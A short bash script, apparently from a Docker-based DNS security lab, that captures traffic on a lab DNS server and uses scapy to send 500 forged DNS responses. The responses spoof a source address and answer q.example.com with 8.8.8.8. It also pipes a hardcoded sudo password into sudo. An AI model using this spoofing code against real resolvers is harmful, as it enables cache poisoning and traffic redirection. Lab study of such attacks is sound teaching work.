#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
c local-dns-server-10.9.0.53 pkill tcpdump
c seed-attacker pkill -f attack
sleep 1

echo "=== 高速连发 500 个（同源 172.64.32.162）"
printf 'dees\n' | $D docker exec -d local-dns-server-10.9.0.53 tcpdump -i eth0 -n -s0 -w /tmp/capE.pcap 'udp and dst port 33333'
sleep 1
printf 'dees\n' | $D python3 -c "
from scapy.all import *
p = IP(src='172.64.32.162', dst='10.9.0.53')/UDP(sport=53, dport=33333, chksum=0)/DNS(
    id=0x4246, qr=1, aa=1, qdcount=1, ancount=1, qd=DNSQR(qname='q.example.com'),
    an=DNSRR(rrname='q.example.com', type='A', ttl=60, rdata='8.8.8.8'))
send(p*500, verbose=0)
" 2>&1 | tail -1
sleep 3
c local-dns-server-10.9.0.53 pkill -INT tcpdump
sleep 1
echo "--- 端口分布（正确应为 53）"
c local-dns-server-10.9.0.53 tcpdump -r /tmp/capE.pcap -nn 2>&1 | awk '{print $3}' | sort | uniq -c | sort -rn | head -5
echo "--- 前 3 条"
c local-dns-server-10.9.0.53 tcpdump -r /tmp/capE.pcap -nn 2>&1 | head -3
echo "=== DONE"
